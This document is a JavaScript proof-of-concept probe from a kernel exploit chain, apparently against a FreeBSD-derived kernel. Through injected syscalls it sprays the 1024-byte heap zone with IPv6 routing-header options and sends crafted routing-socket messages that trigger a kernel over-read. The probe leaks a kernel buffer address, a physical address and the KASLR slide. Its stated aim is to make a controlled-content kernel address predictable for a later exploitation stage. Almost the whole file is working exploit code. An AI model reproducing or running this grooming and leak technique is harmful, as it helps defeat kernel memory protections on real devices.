// LINCHPIN probe v2 (grooming): the spray-between variant (dce_f12spray.js) showed the 1024 msg-copy
// zone's first-leak VA is NOT deterministic across fresh processes (0x3dff800/0x7ef00000/0x4b8a6000),
// BUT sustained spray drove two consecutive processes into the SAME hot slab (0x4b8a6xxx, adjacent
// 0x1000) because UMA slabs persist across process death. Hypothesis: spray the 1024 zone HARD BEFORE
// the first leak (warm it to the hot slab); then the leak's msg-copy buffer lands at a predictable VA
// that recurs across reopens. If leak1 converges to a stable VA across runs => we can pre-place
// controlled content there and the linchpin (a known controlled-content kernel VA) is solved.
//   Compare the first `author+0x88(msgbuf)` line ACROSS reopens: stable => FEASIBLE; varies => dead.
// Read-only, NO kernel writes/fire. Lint: ./lint.sh.

function poc_syscall(id, args = []) { return { rax: id, address: native_context.targets.syscall_wrapper, args: args }; }

const AF_ROUTE = 17, SOCK_RAW_L = 3;
const RTM_VERSION = 5, RTM_GET = 4;
const RTA_DST = 0x1, RTA_GENMASK = 0x8, RTA_AUTHOR = 0x40;
const RTM_HDR = 0x98, RTM_SEQ_MAGIC = 0x13371337, MSG_DONTWAIT = 0x80, SO_USELOOPBACK = 0x40;
const SYS_WRITE = 0x4, SYS_RECVFROM = 0x1d, SYS_SETSOCKOPT = 0x69, SYS_SOCKET = 0x61, SYS_NANOSLEEP = 0xf0;
const LVL_IPV6 = 41, OPT_RTHDR = 51;
const DMAP_BASE = 0xffffd89d00000000n;
const SPRAY_N = 30;          // 1024-zone grooming spray BEFORE the leaks
const SPRAY_L = 1016;        // malloc(1016) -> 1024 zone (same bucket as the 0x400 msg-copy buffer)
// SOL_SOCKET (0xffff), AF_INET, AF_INET6, SOCK_DGRAM from core.js.

let st = null;

function build_rtmsg(malloc, dstmagic) {
  const dst_off = RTM_HDR, genmask_off = dst_off + 0x10, author_off = genmask_off + 0x100;
  const author_len = 0xff, msglen = author_off + 0x100;   // -> msg-copy round_up(.,0x400)=0x400 (1024 zone)
  const msg = malloc(msglen);
  for (let i = 0; i < msglen; i += 8) write64(msg + i, 0n);
  write16(msg + 0x00, msglen); write8(msg + 0x02, RTM_VERSION); write8(msg + 0x03, RTM_GET);
  write32(msg + 0x0c, RTA_DST | RTA_GENMASK | RTA_AUTHOR); write32(msg + 0x14, RTM_SEQ_MAGIC);
  write8(msg + dst_off + 0x00, 0x10); write8(msg + dst_off + 0x01, AF_INET);
  write32(msg + dst_off + 0x04, 0x0100007f); write32(msg + dst_off + 0x08, dstmagic);
  write8(msg + genmask_off + 0x00, 0xff);
  write8(msg + author_off + 0x00, author_len); write8(msg + author_off + 0x01, AF_INET6);
  return { msg, msglen };
}

function route_seq(calls, msg, msglen, reply, cap, one, ts) {
  const s = poc_syscall(SYS_SOCKET, [AF_ROUTE, SOCK_RAW_L, 0]);
  const o = poc_syscall(SYS_SETSOCKOPT, [0, SOL_SOCKET, SO_USELOOPBACK, one, 4]);
  const w = poc_syscall(SYS_WRITE, [0, msg, msglen]);
  const n = poc_syscall(SYS_NANOSLEEP, [ts, 0]);
  const r = poc_syscall(SYS_RECVFROM, [0, reply, cap, MSG_DONTWAIT, 0, 0]);
  s.forward = [{ to: o, arg: 0 }, { to: w, arg: 0 }, { to: r, arg: 0 }];
  calls.push(s, o, w, n, r);
  return calls.length - 1;   // slot index of the recv (0-based in calls; +1 for getpid at result time)
}

function poc_run() {
  const backing = native_context.stage.backing;
  const m1 = build_rtmsg(malloc, 0xdeadc0de);
  const m2 = build_rtmsg(malloc, 0xfeedface);
  const cap = 0x800;
  const reply1 = malloc(cap), reply2 = malloc(cap);
  const one = malloc(4); write32(one, 1);
  const ts = malloc(0x10); write64(ts + 0, 0n); write64(ts + 8, 10000000n);

  const sbuf = malloc(SPRAY_L);
  for (let i = 0; i < SPRAY_L; i += 8) write64(sbuf + i, 0xa5a5a5a5a5a5a5a5n);
  write8(sbuf + 0, 0); write8(sbuf + 1, (SPRAY_L / 8) - 1); write8(sbuf + 2, 0);
  write8(sbuf + 3, ((SPRAY_L / 8) - 1) >> 1); write32(sbuf + 4, 0);

  st = { backing, reply1_off: reply1 - backing, reply2_off: reply2 - backing, cap };

  const calls = [];
  // groom FIRST: warm the 1024 zone to its hot slab before any leak
  for (let i = 0; i < SPRAY_N; i++) {
    const isk = poc_syscall(SYS_SOCKET, [AF_INET6, SOCK_DGRAM, 0]);
    const rth = poc_syscall(SYS_SETSOCKOPT, [0, LVL_IPV6, OPT_RTHDR, sbuf, SPRAY_L]);
    isk.forward = [{ to: rth, arg: 0 }];
    calls.push(isk, rth);
  }
  const i1 = route_seq(calls, m1.msg, m1.msglen, reply1, cap, one, ts);
  const i2 = route_seq(calls, m2.msg, m2.msglen, reply2, cap, one, ts);
  st.r1 = i1 + 1; st.r2 = i2 + 1;   // +1 for getpid occupying result slot 0
  return calls;
}

function dump_leak(tag, reply_off, got) {
  const s = st;
  if (got <= 0) { beacon(tag, `recv=${got} — over-read did not fire`); flush_beacons(); return null; }
  const len = Math.min(got, s.cap);
  const b = new Uint8Array(len);
  for (let i = 0; i < len; i++) b[i] = stage_view.getUint8(reply_off + i);
  let author = -1;
  for (let i = RTM_HDR; i + 1 < len; i++) { if (b[i] === 0xff && b[i + 1] === 0x1c) { author = i; break; } }
  if (author < 0) { beacon(tag, 'AUTHOR not found'); flush_beacons(); return null; }
  const readq = (o) => { let v = 0n; for (let k = 7; k >= 0; k--) v = (v << 8n) | BigInt(b[o + k] | 0); return v; };
  const bufVA = readq(author + 0x88), bufSz = readq(author + 0x90), r15 = readq(author + 0xa8);
  const slide = r15 - 0xffffffff83b5c310n;
  const phys = bufVA >= DMAP_BASE ? bufVA - DMAP_BASE : -1n;
  beacon(tag, `author+0x88(msgbuf)=0x${bufVA.toString(16)} +0x90(size)=0x${bufSz.toString(16)} phys=0x${phys.toString(16)} slide=0x${slide.toString(16)}`);
  flush_beacons();
  return { bufVA, bufSz };
}

function poc_main() {
  if (!st) { beacon('F12GRM', 'state missing'); flush_beacons(); return; }
  const slot = (i) => stage_view.getInt32(RESULT_OFF + i * 8, true);
  const g1 = slot(st.r1), g2 = slot(st.r2);
  beacon('F12GRM', `recv1=${g1} recv2=${g2} groom_n=${SPRAY_N} spray_L=${SPRAY_L} (1024 zone, spray BEFORE leaks)`);
  flush_beacons();
  const L1 = dump_leak('F12GRM', st.reply1_off, g1);
  const L2 = dump_leak('F12GRM', st.reply2_off, g2);
  let v;
  if (!L1 || !L2) v = 'one leak failed — rerun.';
  else {
    const d = L2.bufVA > L1.bufVA ? L2.bufVA - L1.bufVA : L1.bufVA - L2.bufVA;
    v = `post-groom leak1=0x${L1.bufVA.toString(16)} leak2=0x${L2.bufVA.toString(16)} |delta|=0x${d.toString(16)}. COMPARE leak1 across reopens: if it recurs at a STABLE VA, grooming makes the msg-copy VA predictable => linchpin controlled-content VA FEASIBLE. If leak1 still varies, the 1024 zone is non-groomable => pivot to F7 race-PoC.`;
  }
  beacon('F12GRM', `VERDICT ${v}`);
  flush_beacons();
}
